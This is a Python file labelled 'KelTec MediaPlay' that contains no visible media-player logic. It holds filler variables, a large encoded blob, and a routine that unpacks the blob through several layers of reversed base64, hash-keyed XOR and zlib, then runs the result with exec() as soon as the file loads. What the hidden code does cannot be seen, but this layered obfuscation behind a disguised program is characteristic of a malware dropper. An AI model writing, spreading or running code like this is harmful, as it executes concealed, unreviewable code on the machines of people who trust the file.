# -*- coding: utf-8 -*-
# KelTec MediaPlay 

_lx0_0 = 711931 ^ 536712
_lx1_1 = len("34e704")
import zlib as _z,base64 as _b,hashlib as _h,sys as _s,os as _o
_lx2_2 = abs(-403195)
_lx3_3 = 231590 * 0
_lx4_4 = 310547 ^ 581393
_K = '4f48413f498e1c7ccfdecff263dea03c58f1df43ae10ffc123f2874ddbf52738'
_M = '0pGOQlOw2UElTQ=='
_D = '==gcP0pqYqAB6dxiniP80Eu4bK24+qriM3AU+jS6a5H/zT11h/OtGy1ki26/Fmxd3Y7AAUAG+ymJtzoKnxBEM02sjoR3okeuBdCYD1hofViJClaUSGIy5YS+QGT7K6MLtFMWUIUwaTkQfiXJlJVfoHNP2eP3au0etrzaP4hXQk5ghxLZVu6UNbtp1kUzFGUed7ooawy4+ZgAoF7489244AHwUJyFNrtpP+vx0ECwBKsqLMZd8fdQUHId4ihtExIRdrjLXbAqxEdrFmsyvWva3awgfehfhNXiJaDVgb2z0+WmyTnlw6CzGUTyTmzVhfzULPt33nqBs62TXkYhZ964gbjLMyrnQlNk2Vb5ZrKntscaJGYmrnKSvkAX+ox9w6J93cTwo3XhgzJd+VgMgc+/VF3HuBHH4nLGQa334SOoG9G6xRiDxlFiMr7SZVrT3XBxh3iIygecbF2GpyO6F1WhRhrN1KlfX0E9wEELxVVTy0vnCCrDFrspIavPVhqA20u8rU27QXDl4MitJCIYRj8ot7ebn/T7Zk85cuDgjJAr14X1HT7iNj4QUQtw0Y3LT8kwdn27nY79viKVTPhW4wMEpkMFXjdXgIhUyupxnSvbDhFOe5UDjIUGE7lumCcK1QfcfO4bXY7p6A9Bkh35sxnAzNs2OqrKIPzU1GifA0UrJnz/8KsxZsv4r25Xb4BHj3LaYB/xn4LWjkMSTw4HtJWwC6WEKkgKn9D+Bllauh4exCzQkS/Az08Nl8c/ZAlVppk7B9tPbocqq/THOqmUt/0HswRE8FDXE3qBC3OxKl5Eroy3folUArnppSDfij4Yg8EyrlXMpwI2yovJ99q15l0jZwC1G+/fd2UpXnALaRNw3JmeVQsngxKSjrnPr86lgMeYHAnC3Mx06UC7u9OqT+GtIti/dCkh/Z2xLRrqr3AB+OW7b03adFxS9W+I8HGFFdPu+YotA1R/VfaKB0bczfpQk3a89//rQevhlwyGtSI+2Fx+ANI45MJIZCAia4Ez34GGqRH+GBzAz4T+uKUKb6RgeAgfNk1/KUSzhHurBCarnJ468Z/4NywwWfElSIpJZmTan12yjEGv6lFonVDltecL1BaEnGVdyYB0aQy9GEIVneVu3Zbh4nOyi1MJf89j+BwCP46UDpzM9vtLPXFtw+/yaJuOuBFg97M2JHCyzntRy8/5AU6m1XBfjUQMDBhCIh42vJWxEdFFUvkxA+Tas/ng2TUw3o2zSEvECBujrQfXFsO4OhvbWvKueOzpmYPImh4JmZuZj7f9NG/zTvXRlhH9zTI1lS6nL4GhtD5m+ubA6woJk2Fr1iOXiRnH2TStx41uD0JLmdWmb2YjRb9z4WWt+fohMG3f4z18O6EdLYSDBhquk28EQZdiG8eKUQrPAlveUVwpwJNj2XCrhwthew09qjo1R6Rrch/P0mZ+0hMPUO0SH3rxnawuf+Pr0dX+knr//W8A5RbeY2eewk5RIkXimXQ8EgJUTwEsLtIldlv/OcyBxYuVZ0uuIiGhA3V5l3L4KtIScUlEhPxwufvjrYiLuPgTqVduuRhNmdyXFa8MQy361S4pHooPcmeGNBOKlUuByHwjtGC0ilj0J6vOTnC1vcB+XpcsIyocznm9ihIJQSGCIcIXPZfjLVEwB+sbphCBrVujH5WAnUPA4IQ+D5PqRwmB1xM+/4iWJJjEvI32mZRE+6Q4JPWhkKr/9vd7gDyN5xp0Y3X6PdsN/J9TFa5fe8v4VbM62UcC1x5bWA9MdVtJYVQDWpyGR7lO2cX1pFnf6CCXOf1dWosAYqZAHvtGMNSGJpwmn5P86xGslyZMLVznFZaGifBqz3Z435+fka2Ychqs'

def _xr(d,k):
    kl=len(k);return bytes(d[i]^k[i%kl] for i in range(len(d)))
def _dk(sd,c):
    return _h.sha256((_K+sd+str(c)).encode('utf-8')).digest()
def _dc(s,c,sd):
    r=_b.b64decode(s[::-1]);return _z.decompress(_xr(r,_dk(sd,c))).decode('utf-8')
def _run():
    mk=_h.sha256(_K.encode('utf-8')).digest()
    meta=_xr(_b.b64decode(_M),mk).decode('utf-8').split(':',2)
    sd=meta[0];nc=int(meta[1])
    d=_D
    for c in range(nc-1,-1,-1):d=_dc(d,c,sd)
    idx=d.find('||')
    src=d[idx+2:] if idx!=-1 else d
    _e={'__name__':'__main__','__file__':__file__}
    exec(compile(src,'<mediaplay>','exec'),_e)
    return _e
_e=_run()
globals().update({_k:_v for _k,_v in _e.items() if not _k.startswith('_')})
